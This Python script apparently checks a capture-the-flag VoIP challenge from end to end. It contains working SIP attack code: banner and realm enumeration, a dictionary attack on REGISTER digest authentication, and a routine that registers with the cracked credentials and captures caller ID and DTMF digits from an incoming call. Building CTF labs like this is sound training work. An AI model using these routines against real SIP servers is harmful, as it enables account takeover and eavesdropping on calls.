#!/usr/bin/env python3
"""
Minimal, dependency-free SIP client used ONLY by vm/scripts/verify.sh (run
from the ctfbuilder account, standing in for "the player's own attacking
machine") to prove the real SIP/RTP chain end-to-end. Not installed on the
box itself, and not shipped to players -- equivalent to real tools like
sipvicious (svmap/svwar/svcrack) and a softphone, performed directly in
Python so verify.sh has no extra runtime dependencies to install.

Subcommands:
  banner HOST PORT                      -- OPTIONS banner grab (flag 1 proof)
  realm HOST PORT EXT                   -- unauthenticated REGISTER, print
                                            the WWW-Authenticate realm (flag 2 proof)
  crack HOST PORT EXT WORDLIST          -- real REGISTER digest-auth dictionary
                                            attack; prints the password on success
  listen-call HOST PORT EXT PASSWORD LOCAL_IP TIMEOUT
                                         -- REGISTER with the given password,
                                            then wait for ONE inbound INVITE,
                                            answer it, negotiate RFC4733 DTMF,
                                            and print the Caller-ID display
                                            name plus the decoded DTMF digit
                                            string
"""
import socket
import hashlib
import re
import sys
import random
import time
import threading

DTMF_MAP = {10: "*", 11: "#", 12: "A", 13: "B", 14: "C", 15: "D"}


def digest_response(method, uri, ext, realm, nonce, password, qop=None, nc="00000001", cnonce="abcd1234"):
    ha1 = hashlib.md5(f"{ext}:{realm}:{password}".encode()).hexdigest()
    ha2 = hashlib.md5(f"{method}:{uri}".encode()).hexdigest()
    if qop:
        return hashlib.md5(f"{ha1}:{nonce}:{nc}:{cnonce}:{qop}:{ha2}".encode()).hexdigest()
    return hashlib.md5(f"{ha1}:{nonce}:{ha2}".encode()).hexdigest()


def parse_challenge(resp):
    m = re.search(r'Digest\s+(.*)', resp)
    if not m:
        return None
    return dict(re.findall(r'(\w+)="?([^",]*)"?', m.group(1)))


def cmd_banner(host, port):
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.bind(("0.0.0.0", 0))
    sock.settimeout(5)
    local_port = sock.getsockname()[1]
    branch = f"z9hG4bK-{random.randint(0,99999999)}"
    msg = (
        f"OPTIONS sip:{host} SIP/2.0\r\n"
        f"Via: SIP/2.0/UDP 127.0.0.1:{local_port};rport;branch={branch}\r\n"
        f"Max-Forwards: 70\r\n"
        f"From: <sip:probe@{host}>;tag=probetag\r\n"
        f"To: <sip:{host}>\r\n"
        f"Call-ID: banner-{random.randint(0,99999)}\r\n"
        f"CSeq: 1 OPTIONS\r\n"
        f"Contact: <sip:probe@127.0.0.1:{local_port}>\r\n"
        f"Content-Length: 0\r\n\r\n"
    )
    sock.sendto(msg.encode(), (host, int(port)))
    buff, _ = sock.recvfrom(8192)
    resp = buff.decode(errors="replace")
    m = re.search(r'(?:Server|User-Agent):\s*(.*)', resp)
    print(m.group(1).strip() if m else "NO-BANNER-FOUND")


def register_once(host, port, ext, password, cseq_start=1, sock=None, local_port=None):
    owns_sock = sock is None
    if sock is None:
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sock.bind(("0.0.0.0", 0))
    sock.settimeout(5)
    local_port = local_port or sock.getsockname()[1]
    branch = f"z9hG4bK-{random.randint(0,99999999)}"
    call_id = f"verify-{random.randint(0,99999)}"

    def build(auth_header=None, cseq=1, expires=120):
        m = (
            f"REGISTER sip:{host} SIP/2.0\r\n"
            f"Via: SIP/2.0/UDP 127.0.0.1:{local_port};rport;branch={branch}\r\n"
            f"Max-Forwards: 70\r\n"
            f"From: <sip:{ext}@{host}>;tag=verifytag\r\n"
            f"To: <sip:{ext}@{host}>\r\n"
            f"Call-ID: {call_id}\r\n"
            f"CSeq: {cseq} REGISTER\r\n"
            f"Contact: <sip:{ext}@127.0.0.1:{local_port}>\r\n"
            f"Expires: {expires}\r\n"
        )
        if auth_header:
            m += auth_header + "\r\n"
        m += "Content-Length: 0\r\n\r\n"
        return m

    sock.sendto(build(cseq=cseq_start).encode(), (host, int(port)))
    buff, _ = sock.recvfrom(8192)
    resp = buff.decode(errors="replace")
    params = parse_challenge(resp)
    if not params:
        if owns_sock:
            sock.close()
        return resp, None, sock, local_port

    realm = params.get("realm", "")
    nonce = params.get("nonce", "")
    qop = params.get("qop")
    uri = f"sip:{host}"
    response = digest_response("REGISTER", uri, ext, realm, nonce, password, qop)
    if qop:
        auth_header = (
            f'Authorization: Digest username="{ext}", realm="{realm}", nonce="{nonce}", '
            f'uri="{uri}", response="{response}", qop={qop}, nc=00000001, cnonce="abcd1234"'
        )
    else:
        auth_header = (
            f'Authorization: Digest username="{ext}", realm="{realm}", nonce="{nonce}", '
            f'uri="{uri}", response="{response}", algorithm=MD5'
        )
    sock.sendto(build(auth_header, cseq=cseq_start + 1).encode(), (host, int(port)))
    buff2, _ = sock.recvfrom(8192)
    resp2 = buff2.decode(errors="replace")
    return resp, resp2, sock, local_port


def cmd_realm(host, port, ext):
    first, _, sock, _ = register_once(host, port, ext, "irrelevant-no-creds-sent-yet")
    m = re.search(r'realm="([^"]*)"', first)
    print(m.group(1) if m else "NO-REALM-FOUND")
    sock.close()


def cmd_crack(host, port, ext, wordlist_path):
    with open(wordlist_path) as f:
        words = [w.strip() for w in f if w.strip()]
    for pw in words:
        first, second, sock, _ = register_once(host, port, ext, pw)
        sock.close()
        if second and second.startswith("SIP/2.0 200"):
            print(pw)
            return
    print("NOT-FOUND")


def cmd_listen_call(host, port, ext, password, local_ip, timeout):
    timeout = int(timeout)
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.bind((local_ip, 0))
    local_port = sock.getsockname()[1]
    first, second, sock, local_port = register_once(host, port, ext, password, sock=sock, local_port=local_port)
    if not second or not second.startswith("SIP/2.0 200"):
        print(f"REGISTER-FAILED first={first} second={second}")
        return

    rtp_sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    rtp_sock.bind((local_ip, 0))
    rtp_port = rtp_sock.getsockname()[1]
    rtp_sock.settimeout(1)

    digits = []
    seen_timestamps = set()

    def rtp_listener(stop_at):
        while time.time() < stop_at:
            try:
                data, _ = rtp_sock.recvfrom(2048)
            except socket.timeout:
                continue
            if len(data) < 16:
                continue
            pt = data[1] & 0x7F
            if pt != 101:
                continue
            # RFC4733/2833: the END event is sent 2-3 times for loss
            # resilience, each with a DIFFERENT sequence number but the
            # SAME RTP timestamp (bytes 4-7) -- dedup on timestamp, not
            # sequence number, or each digit gets counted multiple times.
            timestamp = data[4:8]
            payload = data[12:]
            event = payload[0]
            end_bit = bool(payload[1] & 0x80)
            if end_bit and timestamp not in seen_timestamps:
                seen_timestamps.add(timestamp)
                digit = str(event) if event <= 9 else DTMF_MAP.get(event, "?")
                digits.append(digit)

    sock.settimeout(timeout)
    caller_id = "NO-CALL-RECEIVED"
    deadline = time.time() + timeout
    try:
        while time.time() < deadline:
            sock.settimeout(max(1, deadline - time.time()))
            data, addr = sock.recvfrom(8192)
            msg = data.decode(errors="replace")
            first_line = msg.splitlines()[0]
            if first_line.startswith("INVITE"):
                headers = {}
                for line in msg.split("\r\n"):
                    if ":" in line and not line.startswith(("INVITE", "SIP/2.0")):
                        k, v = line.split(":", 1)
                        headers.setdefault(k.strip(), v.strip())
                from_h = headers.get("From", "")
                m = re.search(r'"([^"]*)"', from_h)
                caller_id = m.group(1) if m else from_h
                call_id = headers.get("Call-ID", "x")
                via = headers.get("Via", "")
                cseq = headers.get("CSeq", "1 INVITE")
                to_h = headers.get("To", "") + ";tag=verifyanswertag"
                sdp_body = (
                    f"v=0\r\no=- 0 0 IN IP4 {local_ip}\r\ns=-\r\n"
                    f"c=IN IP4 {local_ip}\r\nt=0 0\r\n"
                    f"m=audio {rtp_port} RTP/AVP 0 101\r\n"
                    f"a=rtpmap:0 PCMU/8000\r\na=rtpmap:101 telephone-event/8000\r\n"
                    f"a=fmtp:101 0-15\r\n"
                )
                resp_200 = (
                    f"SIP/2.0 200 OK\r\nVia: {via}\r\nFrom: {from_h}\r\nTo: {to_h}\r\n"
                    f"Call-ID: {call_id}\r\nCSeq: {cseq}\r\n"
                    f"Contact: <sip:{ext}@{local_ip}:{local_port}>\r\n"
                    f"Content-Type: application/sdp\r\nContent-Length: {len(sdp_body)}\r\n\r\n{sdp_body}"
                )
                sock.sendto(resp_200.encode(), addr)
                listener = threading.Thread(target=rtp_listener, args=(time.time() + 12,), daemon=True)
                listener.start()
                listener.join(timeout=14)
                break
            elif first_line.startswith("BYE"):
                break
    except socket.timeout:
        pass

    print(f"CALLERID={caller_id}")
    print(f"DTMF={''.join(digits)}")


def main():
    if len(sys.argv) < 2:
        print(__doc__, file=sys.stderr)
        sys.exit(2)
    cmd = sys.argv[1]
    args = sys.argv[2:]
    if cmd == "banner":
        cmd_banner(*args)
    elif cmd == "realm":
        cmd_realm(*args)
    elif cmd == "crack":
        cmd_crack(*args)
    elif cmd == "listen-call":
        cmd_listen_call(*args)
    else:
        print(f"unknown subcommand: {cmd}", file=sys.stderr)
        sys.exit(2)


if __name__ == "__main__":
    main()
